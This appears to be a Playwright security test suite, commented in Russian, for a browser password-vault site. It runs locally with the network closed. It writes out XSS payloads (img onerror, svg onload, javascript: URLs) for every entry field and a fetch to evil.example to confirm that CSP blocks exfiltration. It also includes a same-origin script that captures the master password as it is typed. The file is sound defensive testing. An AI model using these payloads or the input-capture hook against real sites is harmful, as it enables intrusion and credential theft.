// Атаки на сайт в настоящем Chrome. Сеть закрыта: сейф тестовый, на серверы SHUT ничего не уходит.
import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { join, extname, normalize } from "node:path";
import { createRequire } from "node:module";
import { ROOT, check, finish } from "./lib.mjs";
const require = createRequire(import.meta.url);
const { chromium } = await import(process.env.PLAYWRIGHT || require.resolve("playwright")).then(m => m.default || m);
const MIME = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png", ".jpg": "image/jpeg", ".webmanifest": "application/json" };
const srv = createServer(async (q, r) => {
  const p = decodeURIComponent(new URL(q.url, "http://x").pathname);
  if (p.startsWith("/other/")) { r.writeHead(200, { "Content-Type": "text/html" }); return r.end("<!doctype html><title>other</title><body>"); }
  const f = normalize(join(ROOT, p.replace(/^\/seif\//, "/").replace(/\/$/, "/index.html")));
  try { if (!f.startsWith(ROOT)) throw 0; const b = await readFile(f); r.writeHead(200, { "Content-Type": MIME[extname(f)] || "text/plain" }); r.end(b); } catch { r.writeHead(404); r.end(); }
}).listen(0);
await new Promise(r => srv.once("listening", r));
const O = "http://localhost:" + srv.address().port, S = O + "/seif/";
const browser = await chromium.launch({ channel: process.env.CI ? undefined : "chrome", args: ["--no-sandbox"] });
const fresh = async () => { const c = await browser.newContext({ serviceWorkers: "block" }); await c.route(u => u.origin !== O, r => r.abort()); return c; };
const PW = "correct-Horse-battery-77-staple", SECRET = "S3CRET-canary-9f1c";
async function vault(c, list) {
  const p = await c.newPage(); await p.goto(S); await p.waitForFunction(() => { try { return !!WORDS; } catch { return false; } });
  await p.evaluate(async ({ PW, list }) => {
    const k = await phraseToVaultKey(await entropyToMnemonic(rand(16))); await setupDevice(k, PW, null, "Test");
    vaultKey = await importVaultKey(new Uint8Array(await C.exportKey("raw", k))); entries = list.map(migrateEntry); await persist(); openVaultView();
  }, { PW, list });
  return p;
}
const now = Date.now(), X = `"'><img src=x class=pwn onerror="window.pwn=1"><svg class=pwn onload=window.pwn=1>`;
const evil = t => ({ id: X + t, type: t, title: X, login: X, pass: X, url: "javascript:window.pwn=1//" + X, note: X + "\n[a](https://a.b/\"onmouseover=window.pwn=1)", category: X, number: X, exp: X, cvv: X, totp: X, body: X + "\n# " + X + "\n- [ ] " + X + "\n|a|\n|-|\n|=" + X + "|\n```" + X + "\n```", color: X, priority: X, created: now, updated: now, pwChanged: now, fav: true, pinned: true, f: { num: X, holder: X, fmt: X, number: X, expires: X, seed: X }, custom: [{ k: X, v: X }], att: [{ n: X, t: "image/svg+xml", s: 5, d: "data:x;base64,PHN2Zy8+" }], history: [{ pass: X, at: now }], subs: [{ t: X, done: false }], start: "2026-12-29T10:00", end: "2026-12-29T11:00", repeat: X, location: X, meet: "javascript:1", guests: X, due: "2026-12-29", tags: [X] });
const TYPES = ["login", "note", "card", "wifi", "doc", "crypto", "key", "bank", "contact", "custom", "loyalty", "event", "task", "page", X];

await check("Вредный текст в любом поле записи не превращается в код (XSS)", async () => {
  const c = await fresh(), p = await vault(c, []); const hits = new Set(); let seen = 0;
  for (const t of TYPES) {
    await p.evaluate(async e => { entries = [e]; try { await persist(); } catch {} }, evil(t));
    for (const v of ["home", "vault", "notes", "tasks", "calendar", "audit"]) {
      const r = await p.evaluate(async ({ v }) => {
        try { if (v === "audit") audit(); else setView(v); } catch {} try { selectedId = entries[0].id; render(); renderDetail(); } catch {}
        await new Promise(r => setTimeout(r, 30)); const n = document.querySelectorAll(".pwn").length + document.querySelectorAll('a[href^="javascript:"]').length + (window.pwn ? 100 : 0); const len = document.body.innerText.includes("onerror"); document.querySelectorAll(".pwn").forEach(x => x.remove()); return [n, len];
      }, { v }); if (r[0]) hits.add(`${t.startsWith('"') ? "неизвестный тип" : t} → ${v}${r[0] >= 100 ? " (код выполнился)" : ""}`); if (r[1]) seen++;
    }
  }
  await c.close(); if (seen < 10) return "проверка не увидела записи на экране: " + seen;
  return !hits.size || "разметка проникла: " + [...hits].join("; ") + ". Код не выполнился: его остановила CSP";
}, "warn");
await check("Если разметка всё же проникнет, CSP не даст выполнить код и отправить данные наружу", async () => {
  const c = await fresh(), p = await vault(c, []);
  const r = await p.evaluate(async () => { const d = document.createElement("div"); d.innerHTML = '<img src=x onerror="window.pwn=1">'; document.body.append(d); const s = document.createElement("script"); s.textContent = "window.pwn=2"; document.body.append(s); await new Promise(r => setTimeout(r, 200)); let ev = "blocked"; try { eval("1"); ev = "eval"; } catch {} let net = "blocked"; const viol = new Promise(r => { document.addEventListener("securitypolicyviolation", () => r("blocked")); setTimeout(() => r("open"), 500); }); fetch("https://evil.example/?x").catch(() => {}); net = await viol; return [window.pwn, ev, net]; });
  await c.close(); return (!r[0] && r[1] === "blocked" && r[2] === "blocked") || JSON.stringify(r);
});
await check("Пароли не лежат в памяти браузера открытым текстом", async () => {
  const c = await fresh(), p = await vault(c, [{ id: "a", type: "login", title: SECRET, login: SECRET, pass: SECRET, url: "https://a.b" }]);
  const s = await p.evaluate(async () => JSON.stringify(localStorage) + JSON.stringify(sessionStorage) + document.cookie + JSON.stringify(await indexedDB.databases())); await c.close();
  return (!s.includes(SECRET) && !s.includes(PW) && !s.includes("vault.session")) || "найдены открытые данные";
});
await check("После блокировки на странице и в переменных не остаётся секретов", async () => {
  const c = await fresh(), p = await vault(c, [{ id: "a", type: "login", title: SECRET, login: SECRET, pass: SECRET, url: "https://a.b", note: SECRET }, { id: "n", type: "page", title: SECRET, body: SECRET }]);
  await p.evaluate(() => { selectedId = "a"; render(); renderDetail(); startEdit(entries[0]); setView("notes"); selectedId = "n"; renderNotes(); setView("home"); });
  const before = await p.evaluate(s => document.documentElement.outerHTML.includes(s), SECRET);
  const r = await p.evaluate(s => { lock(); const vals = [...document.querySelectorAll("input,textarea")].map(x => x.value).join("|"); return { dom: document.documentElement.outerHTML.includes(s), vals: vals.includes(s), key: vaultKey !== null, n: entries.length }; }, SECRET); await c.close();
  return !before ? "проверка не увидела секрет до блокировки" : (!r.dom && !r.vals && !r.key && !r.n) || JSON.stringify(r);
});
await check("Бездействие закрывает сейф", async () => {
  const c = await fresh(), p = await vault(c, []); const r = await p.evaluate(() => { lastAct = Date.now() - 6 * 60000; lockIfStale(); return vaultKey === null; }); await c.close(); return r || "сейф остался открыт";
});
await check("Неверный пароль не открывает сейф, после 3 ошибок включается пауза", async () => {
  const c = await fresh(), p = await vault(c, []); await p.evaluate(() => lock());
  for (let i = 0; i < 3; i++) { await p.evaluate(i => { $("unlock-pw").value = "wrong-password-" + i; $("b-unlock").click(); }, i); await p.waitForFunction(n => (store.get().fails || 0) > n, i, { timeout: 60000 }); await p.waitForFunction(() => !$("b-unlock").disabled); }
  const r = await p.evaluate(() => [vaultKey === null, store.get().lockUntil > Date.now()]); await c.close(); return (r[0] && r[1]) || JSON.stringify(r);
});
await check("Сайт нельзя показать внутри чужой страницы (кликджекинг)", async () => {
  const c = await fresh(), p = await c.newPage(); await p.goto(O + "/other/"); const bad = [];
  for (const f of ["index.html", "help.html", "security.html", "generator.html", "s.html"]) {
    await p.evaluate(u => { document.body.innerHTML = ""; const i = document.createElement("iframe"); i.sandbox = "allow-scripts allow-same-origin"; i.src = u; document.body.append(i); }, S + f); await p.waitForTimeout(900);
    const fr = p.frames().find(x => x.url().includes(f)); const t = fr ? await fr.evaluate(() => (document.body ? document.body.innerText : "").trim().length).catch(() => 0) : 0; if (t > 40) bad.push(f);
  }
  await c.close(); return !bad.length || "открывается во фрейме: " + bad.join(", ");
}, "warn");
await check("Ссылка «Поделиться» с javascript: не становится нажимаемой", async () => {
  const c = await fresh(), p = await c.newPage();
  const h = await (async () => { const k = crypto.getRandomValues(new Uint8Array(32)), iv = crypto.getRandomValues(new Uint8Array(12)), key = await crypto.subtle.importKey("raw", k, "AES-GCM", false, ["encrypt"]); const ct = await crypto.subtle.encrypt({ name: "AES-GCM", iv }, key, new TextEncoder().encode(JSON.stringify({ t: X, ty: X, login: X, url: "javascript:alert(1)", pass: X, note: X, custom: [{ k: X, v: X }], ev: { meet: "javascript:alert(1)", start: X } }))); const b = x => Buffer.from(x).toString("base64"); return Buffer.from(JSON.stringify({ k: b(k), iv: b(iv), ct: b(ct) })).toString("base64url"); })();
  await p.goto(S + "s.html#" + h); await p.waitForSelector(".card"); const n = await p.evaluate(() => document.querySelectorAll('.pwn,a[href^="javascript"]').length + (window.pwn ? 1 : 0)); await c.close(); return n === 0 || "проникло: " + n;
});
await check("Угадываемые мастер-пароли не принимаются", async () => {
  const c = await fresh(), p = await vault(c, []); const r = await p.evaluate(l => l.filter(x => !checkNewPassword(x, x)), ["Alexander1990", "Minsk2026Minsk", "Password2026!", "ivanov.ivan.1985", "Samsung12345", "qwertyuiop12", "Privet12345!", "sergey19900512", "Qazwsxedc123!", "Barsik12122012!", "Zhenya1987Gomel!", "Kovalenko1991!", "Novikova_1988!", "Tatyana375291234567", "Shut2026Vault!", "Correct1Horse", "KOVALENKO1991!!", "Барсик12122012!"]); await c.close(); return !r.length || "приняты: " + r.join(", ");
}, "warn");
await check("Пароли из генератора и случайные фразы считаются надёжными", async () => {
  const c = await fresh(), p = await vault(c, []); const r = await p.evaluate(() => { const bad = []; for (let i = 0; i < 300; i++) { const o = [{ mode: "words", len: 24 }, { mode: "chars", len: 16, up: 1, low: 1, dig: 1, sym: 1 }][i % 2], g = genPassword(o); if (checkNewPassword(g, g)) bad.push(g); } const t = performance.now(); strength(genPassword({ mode: "chars", len: 600, up: 1, low: 1, dig: 1 })); strength("a1".repeat(400)); return [bad, performance.now() - t]; }); await c.close();
  return r[0].length <= 3 && r[1] < 500 || r[0].slice(0, 5).join(" ") + " | " + r[1] + " мс";
});
await check("Автотесты приложения (tests.html) проходят", async () => {
  const c = await fresh(), p = await c.newPage(); await p.goto(S + "tests.html"); await p.waitForFunction(() => /ok|bad/.test(document.getElementById("sum").className), null, { timeout: 60000 }); const r = await p.evaluate(() => [document.getElementById("sum").className, document.getElementById("sum").textContent, [...document.querySelectorAll(".t.bad")].map(x => x.textContent).join("; ")]); await c.close(); return r[0].includes("ok") || r.join(" ");
});
await check("Скопированный пароль стирается из буфера, даже если человек ушёл в другую вкладку", async () => {
  const c = await fresh(); await c.grantPermissions(["clipboard-read", "clipboard-write"], { origin: O }); const p = await vault(c, []), q = await c.newPage(); await q.goto(O + "/other/");
  for (const x of [p, q]) await (await c.newCDPSession(x)).send("Emulation.setFocusEmulationEnabled", { enabled: false }); // как у настоящего человека: фокус только у одной вкладки
  await p.bringToFront(); await p.evaluate(s => copySecret(s), SECRET); await q.bringToFront(); const was = await q.evaluate(() => navigator.clipboard.readText()); await q.waitForTimeout(31500);
  await p.bringToFront(); await p.waitForTimeout(1500); const left = await p.evaluate(() => navigator.clipboard.readText()); await c.close();
  return was !== SECRET ? "проверка не смогла скопировать пароль" : left !== SECRET || "через 30 секунд и после возврата пароль всё ещё в буфере, хотя сайт обещает его стереть";
});
await check("Буфер: стирается при первом нажатии, если браузер требует действия человека, а чужой текст не трогается", async () => {
  const c = await fresh(), p = await vault(c, []); // подменяем буфер правилами Firefox и Safari: запись только внутри нажатия
  const r = await p.evaluate(async S => {
    let buf = "", act = true, state = "denied"; const wait = () => new Promise(r => setTimeout(r, 100));
    Object.defineProperty(navigator, "clipboard", { value: { writeText: async t => { if (!act) throw new DOMException("", "NotAllowedError"); buf = t; }, readText: async () => buf } });
    navigator.permissions.query = async () => ({ state });
    const tap = async (type, o) => { act = true; dispatchEvent(new (type === "keydown" ? KeyboardEvent : PointerEvent)(type, o)); await wait(); act = false; };
    const out = {};
    await copySecret(S); act = false; await clipClear(); dispatchEvent(new Event("focus")); await wait(); out.before = buf === S;
    await tap("keydown", { key: "c", ctrlKey: true }); out.ctrl = buf === S; await tap("pointerup"); out.tap = buf === "";
    act = true; await copySecret(S); document.dispatchEvent(new Event("copy")); buf = "моё"; await tap("pointerup"); out.own = buf === "моё";
    act = true; state = "granted"; await copySecret(S); buf = "из другой программы"; await clipClear(); out.other = buf === "из другой программы" && !clipDue;
    act = true; await copySecret(S); await clipClear(); out.same = buf === ""; return out;
  }, SECRET); await c.close(); return Object.values(r).every(Boolean) || JSON.stringify(r);
});
await check("Другой сайт на том же адресе не может добраться до сейфа", async () => {
  // На GitHub Pages все репозитории владельца живут на одном адресе: /seif/ и, например, /translator/
  const c = await fresh(), v = await vault(c, [{ id: "a", type: "login", title: "bank", pass: SECRET }]); await v.close();
  const a = await c.newPage(); await a.goto(O + "/other/"); const prof = await a.evaluate(() => localStorage.getItem("seif.v2"));
  const [pop] = await Promise.all([a.waitForEvent("popup"), a.evaluate(u => { window.w = window.open(u); }, S)]); await pop.waitForFunction(() => { try { return !!WORDS; } catch { return false; } });
  await a.evaluate(() => { w.document.addEventListener("input", e => { if (e.target.id === "unlock-pw") window.stolen = e.target.value; }, true); });
  await pop.evaluate(() => gotoUnlock()); await pop.fill("#unlock-pw", PW); const st = await a.evaluate(() => window.stolen); await c.close();
  return !(prof && st === PW) || "у SHUT общий адрес с другими страницами владельца; исправит только отдельный домен";
}, "warn"); // кодом это не закрыть, поэтому предупреждение
await browser.close(); srv.close(); finish("Сайт в браузере");
